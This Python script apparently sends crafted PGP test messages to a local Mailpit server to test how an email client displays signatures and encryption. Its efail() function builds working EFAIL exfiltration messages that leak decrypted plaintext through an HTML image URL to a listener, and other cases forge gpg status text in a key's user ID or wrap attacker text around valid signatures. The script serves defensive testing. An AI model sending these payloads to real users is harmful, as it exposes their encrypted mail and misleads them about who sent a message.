#!/usr/bin/env python3
"""Deliver a test message to Alice through Mailpit's SMTP.

usage: inject.py <kind> <subject>
  signed      PGP/MIME signed by Bob
  tampered    signed by Bob, body altered after signing
  encrypted   PGP/MIME encrypted to Alice and signed by Bob
  forged-uid  encrypted to Alice, UNSIGNED, from a key whose user ID
              contains gpg status text ("GOODSIG …") — the audit's forgery
  plain       no PGP at all
  self-signed signed by Alice's own (ultimately valid) key
  mismatch    From: Bob, but signed by Eve (whose key Alice has)
  unknown-key signed by a key Alice does not have
  expired-key signed by a key that has expired
  revoked-key signed by a key that is revoked
  long-name   signed by a key whose name fills the label with wide blanks
  enc-unsigned     encrypted to Alice by Bob, not signed
  enc-mismatch     encrypted to Alice, From: Bob, but signed by Eve
  nested           multipart/mixed: attacker text + Bob's valid signed part
  inline-signed    clearsigned by Bob in a text/plain body
  inline-tampered  clearsigned by Bob, text altered after signing
  inline-wrapped   attacker text, then Bob's valid clearsigned block
  efail-mime       EFAIL direct exfiltration: attacker HTML around Bob's
                   encrypted PGP/MIME part, in multipart/mixed
  efail-inline     EFAIL with an armored message inside an HTML <img> URL
  inline-encrypted armored message (to Alice, signed by Bob) in text/plain
  enc-passphrase   PGP/MIME encrypted by Bob to Alice's passphrase-protected
                   second key (~/e2e/dana.fpr)
  enc-passphrase2  the same, to a third passphrase-protected key (~/e2e/erin.fpr)
"""
import os, smtplib, subprocess, sys, uuid

GPG = "/opt/homebrew/bin/gpg"
E2E = os.path.expanduser("~/e2e")
BOB = os.path.join(E2E, "bob-gnupg")
ALICE_FPR = open(os.path.join(E2E, "alice.fpr")).read().strip()


def gpg(home, *args, data=b""):
    cmd = [GPG, "--batch", "--pinentry-mode", "loopback", "--passphrase", "", "--trust-model", "always"]
    if home:
        cmd += ["--homedir", home]
    return subprocess.run(cmd + list(args), input=data, capture_output=True, check=True).stdout


def crlf(text):
    return text.replace("\r\n", "\n").replace("\n", "\r\n")


def envelope(sender, subject, content_type, body):
    return crlf(
        f"From: {sender}\nTo: Alice Test <alice@alp.test>\nSubject: {subject}\n"
        f"Message-ID: <{uuid.uuid4().hex}@alp.test>\nMIME-Version: 1.0\nContent-Type: {content_type}\n\n"
    ) + body


def signed(subject, tamper=False):
    part = crlf("Content-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: 7bit\n\n"
                "This is a signed test message from Bob.\n")
    sig = crlf(gpg(BOB, "--armor", "--detach-sign", "--digest-algo", "SHA256", data=part.encode()).decode())
    if tamper:
        part = part.replace("signed test message", "tampered test message")
    b = "SIG" + uuid.uuid4().hex
    body = (f"--{b}\r\n{part}\r\n--{b}\r\n"
            'Content-Type: application/pgp-signature; name="signature.asc"\r\n\r\n'
            f"{sig}\r\n--{b}--\r\n")
    ct = f'multipart/signed; boundary="{b}"; micalg=pgp-sha256; protocol="application/pgp-signature"'
    return envelope("Bob Test <bob@alp.test>", subject, ct, body)


def encrypted(subject, home, sender, sign, to=ALICE_FPR, also_bob=False):
    inner = crlf("Content-Type: text/plain; charset=utf-8\n\nThis is an encrypted test message.\n")
    args = ["--armor", "--encrypt", "-r", to] + (["--sign"] if sign else [])
    if also_bob:  # like real mail to several people, one in Bcc: Alice lacks that secret key
        args += ["--hidden-recipient", open(os.path.join(E2E, "bob.fpr")).read().strip()]
    cipher = crlf(gpg(home, *args, data=inner.encode()).decode())
    b = "ENC" + uuid.uuid4().hex
    body = (f"--{b}\r\nContent-Type: application/pgp-encrypted\r\n\r\nVersion: 1\r\n\r\n"
            f'--{b}\r\nContent-Type: application/octet-stream; name="encrypted.asc"\r\n\r\n{cipher}\r\n--{b}--\r\n')
    ct = f'multipart/encrypted; boundary="{b}"; protocol="application/pgp-encrypted"'
    return envelope(sender, subject, ct, body)


def signer_home(name, uid, expire="never", faked=None):
    """A one-off signing key in ~/e2e/<name>-gnupg; `faked` creates it at a
    past time, so a short `expire` makes it already expired."""
    home = os.path.join(E2E, name + "-gnupg")
    if not os.path.isdir(home):
        os.makedirs(home, mode=0o700)
        t = ["--faked-system-time", faked] if faked else []
        gpg(home, *t, "--quick-gen-key", uid, "ed25519", "sign,cert", expire)
    return home


def publish(home, revoke=False):
    """Import the key's public half into Alice's keyring, revoked if asked."""
    fpr = gpg(home, "--with-colons", "--list-keys").decode().split("fpr:::::::::")[1].split(":")[0]
    subprocess.run([GPG, "--batch", "--import"], input=gpg(home, "--export", fpr), capture_output=True, check=True)
    if revoke:  # gpg's own revocation certificate, minus its ":" guard
        rev = open(os.path.join(home, "openpgp-revocs.d", fpr + ".rev")).read().replace(":-----BEGIN", "-----BEGIN")
        subprocess.run([GPG, "--batch", "--import"], input=rev.encode(), capture_output=True, check=True)
    return home


def with_alice(home):
    """Let a one-off signing key's homedir encrypt to Alice (and Bob)."""
    bob = open(os.path.join(E2E, "bob.fpr")).read().strip()
    key = subprocess.run([GPG, "--batch", "--export", ALICE_FPR, bob], capture_output=True, check=True).stdout
    gpg(home, "--import", data=key)
    return home


def signed_by(home, subject, sender, faked=None):
    part = crlf("Content-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: 7bit\n\n"
                "This is a signed test message.\n")
    t = ["--faked-system-time", faked] if faked else []
    sig = crlf(gpg(home, *t, "--armor", "--detach-sign", "--digest-algo", "SHA256", data=part.encode()).decode())
    b = "SIG" + uuid.uuid4().hex
    body = (f"--{b}\r\n{part}\r\n--{b}\r\n"
            'Content-Type: application/pgp-signature; name="signature.asc"\r\n\r\n'
            f"{sig}\r\n--{b}--\r\n")
    ct = f'multipart/signed; boundary="{b}"; micalg=pgp-sha256; protocol="application/pgp-signature"'
    return envelope(sender, subject, ct, body)


def nested(subject):
    """Bob's genuine signed part wrapped next to unsigned attacker text."""
    head, inner_body = signed(subject).split("\r\n\r\n", 1)
    inner_ct = head.split("Content-Type: ", 1)[1]
    b = "MIX" + uuid.uuid4().hex
    body = (f"--{b}\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nAttacker text outside the signature.\r\n"
            f"--{b}\r\nContent-Type: {inner_ct}\r\n\r\n{inner_body}\r\n--{b}--\r\n")
    return envelope("Bob Test <bob@alp.test>", subject, f'multipart/mixed; boundary="{b}"', body)


def inline(subject, mode):
    text = "This is an inline test message from Bob.\n"
    if mode == "encrypted":
        out = gpg(BOB, "--armor", "--encrypt", "--sign", "-r", ALICE_FPR, data=text.encode()).decode()
    else:
        out = gpg(BOB, "--clearsign", data=text.encode()).decode()
        if mode == "tampered":
            out = out.replace("inline test message", "inline TAMPERED message")
        elif mode == "wrapped":
            out = "Attacker text outside the signature.\n\n" + out
    return envelope("Bob Test <bob@alp.test>", subject, "text/plain; charset=utf-8", crlf(out))


# Not Bob's address in the name: gpg's search for bob@alp.test would match it.
LONG_UID = "Bob Test" + "　" * 60 + " <long@evil.test>"

LEAK = "http://127.0.0.1:8099/leak?"  # the scenario's listener logs any hit


def efail(subject, mode):
    """EFAIL direct exfiltration (Poddebniak et al., 2018): if the client
    decrypts a part and renders it inside the attacker's HTML, the plaintext
    becomes part of an image URL and is sent to the attacker."""
    text = "This is an encrypted test message.\n"
    cipher = gpg(BOB, "--armor", "--encrypt", "--sign", "-r", ALICE_FPR, data=crlf(
        "Content-Type: text/plain; charset=utf-8\n\n" + text).encode()).decode()
    if mode == "inline":
        body = crlf(f'<html><body><img src="{LEAK}{cipher}"></body></html>\n')
        return envelope("Bob Test <bob@alp.test>", subject, "text/html; charset=utf-8", body)
    e, b = "ENC" + uuid.uuid4().hex, "MIX" + uuid.uuid4().hex
    enc = (f'Content-Type: multipart/encrypted; boundary="{e}"; protocol="application/pgp-encrypted"\r\n\r\n'
           f"--{e}\r\nContent-Type: application/pgp-encrypted\r\n\r\nVersion: 1\r\n\r\n"
           f"--{e}\r\nContent-Type: application/octet-stream\r\n\r\n{crlf(cipher)}\r\n--{e}--\r\n")
    body = (f'--{b}\r\nContent-Type: text/html\r\n\r\n<img src="{LEAK}\r\n'
            f"--{b}\r\n{enc}"
            f'--{b}\r\nContent-Type: text/html\r\n\r\n">\r\n--{b}--\r\n')
    return envelope("Bob Test <bob@alp.test>", subject, f'multipart/mixed; boundary="{b}"', body)


def mallory_home():
    """Mallory's key: its user ID carries gpg status text; only the public
    half reaches Alice's keyring (as a keyserver import would)."""
    home = os.path.join(E2E, "mallory-gnupg")
    if not os.path.isdir(home):
        os.makedirs(home, mode=0o700)
        gpg(home, "--quick-gen-key", "Mallory GOODSIG BBBBBBBBBBBBBBBB Alice <m@evil.test>", "ed25519", "sign,cert", "never")
        fpr = gpg(home, "--with-colons", "--list-keys").decode().split("fpr:::::::::")[1].split(":")[0]
        gpg(home, "--quick-add-key", fpr, "cv25519", "encr", "never")
        subprocess.run([GPG, "--batch", "--import"], input=gpg(home, "--export", fpr), capture_output=True, check=True)
        gpg(home, "--import", data=subprocess.run([GPG, "--export", ALICE_FPR], capture_output=True, check=True).stdout)
    return home


def main():
    kind, subject = sys.argv[1], sys.argv[2]
    msg = {
        "signed": lambda: signed(subject),
        "tampered": lambda: signed(subject, tamper=True),
        "encrypted": lambda: encrypted(subject, BOB, "Bob Test <bob@alp.test>", sign=True),
        "forged-uid": lambda: encrypted(subject, mallory_home(), "Alice <m@evil.test>", sign=False),
        "plain": lambda: envelope("Bob Test <bob@alp.test>", subject, "text/plain; charset=utf-8",
                                  "Plain test message.\r\n"),
        "self-signed": lambda: signed_by(None, subject, "Alice Test <alice@alp.test>"),
        "mismatch": lambda: signed_by(publish(signer_home("eve", "Eve Test <eve@evil.test>")),
                                      subject, "Bob Test <bob@alp.test>"),
        "unknown-key": lambda: signed_by(signer_home("stranger", "Stranger <s@elsewhere.test>"),
                                         subject, "Stranger <s@elsewhere.test>"),
        "expired-key": lambda: signed_by(publish(signer_home("expired", "Old Test <old@alp.test>", "1d",
                                                             "20200101T000000")),
                                         subject, "Old Test <old@alp.test>", faked="20200101T120000"),
        # signed first; the revocation is published below
        "revoked-key": lambda: signed_by(signer_home("revoked", "Revoked Test <rev@alp.test>"),
                                         subject, "Revoked Test <rev@alp.test>"),
        # Wide blanks fill the 64-scalar label cap: the mark after it must stay visible.
        "long-name": lambda: signed_by(publish(signer_home("long", LONG_UID)), subject, "Bob Test <long@evil.test>"),
        "enc-unsigned": lambda: encrypted(subject, BOB, "Bob Test <bob@alp.test>", sign=False),
        "enc-mismatch": lambda: encrypted(subject, with_alice(publish(signer_home("eve", "Eve Test <eve@evil.test>"))),
                                          "Bob Test <bob@alp.test>", sign=True),
        # gpg exits 2 on these although the message decrypts (ERRSIG, no public key)
        "enc-unknown-key": lambda: encrypted(subject, with_alice(signer_home("stranger", "Stranger <s@elsewhere.test>")),
                                             "Stranger <s@elsewhere.test>", sign=True, also_bob=True),
        # R7 revoked this key in Alice's keyring
        "enc-revoked-key": lambda: encrypted(subject, with_alice(signer_home("revoked", "Revoked Test <rev@alp.test>")),
                                             "Revoked Test <rev@alp.test>", sign=True),
        "enc-passphrase": lambda: encrypted(subject, BOB, "Bob Test <bob@alp.test>", sign=True,
                                            to=open(os.path.join(E2E, "dana.fpr")).read().strip()),
        "enc-passphrase2": lambda: encrypted(subject, BOB, "Bob Test <bob@alp.test>", sign=True,
                                             to=open(os.path.join(E2E, "erin.fpr")).read().strip()),
        "nested": lambda: nested(subject),
        "inline-signed": lambda: inline(subject, "signed"),
        "inline-tampered": lambda: inline(subject, "tampered"),
        "inline-wrapped": lambda: inline(subject, "wrapped"),
        "inline-encrypted": lambda: inline(subject, "encrypted"),
        "efail-mime": lambda: efail(subject, "mime"),
        "efail-inline": lambda: efail(subject, "inline"),
    }[kind]()
    if kind == "revoked-key":
        publish(signer_home("revoked", "Revoked Test <rev@alp.test>"), revoke=True)
    with smtplib.SMTP("127.0.0.1", 1025) as s:
        s.sendmail("bob@alp.test", ["alice@alp.test"], msg.encode())
    print("injected", kind)


if __name__ == "__main__":
    main()
